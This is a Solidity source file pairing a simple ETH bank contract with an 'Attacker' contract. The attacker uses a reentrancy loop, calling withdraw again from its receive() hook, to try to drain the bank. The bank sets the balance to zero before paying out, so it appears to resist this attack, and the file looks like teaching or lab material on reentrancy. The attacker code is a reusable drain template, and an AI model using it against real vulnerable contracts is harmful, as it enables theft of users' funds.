// SPDX-License-Identifier: MIT

pragma solidity ^0.8.20;

contract SimpleBank {

    mapping(address => uint256) public userBalance;

    function deposit() public payable {
        require(msg.value >= 1 ether, "Minimum deposit is 1 ETH");
        userBalance[msg.sender] += msg.value;
    }

    function withdraw() public {
        require(userBalance[msg.sender] >= 1 ether, "User has not enough balance");
        require(address(this).balance > 0, "Bank is rekt");

        uint256 balance = userBalance[msg.sender];
        userBalance[msg.sender] = 0;

        (bool success, ) = msg.sender.call{value: balance}("");
        require(success, "fail");
    }

    function totalBalance() public view returns(uint) {
        return address(this).balance;
    }
}


contract Attacker {
    SimpleBank simpleBank;

    constructor(address _simpleBank) {
        simpleBank = SimpleBank(_simpleBank);
    }

    function attack() external payable {
        simpleBank.deposit{value: msg.value}();
        simpleBank.withdraw();
    }

    receive() external payable {
        if (address(simpleBank).balance >= 1 ether) {
            simpleBank.withdraw();
        }
    }
}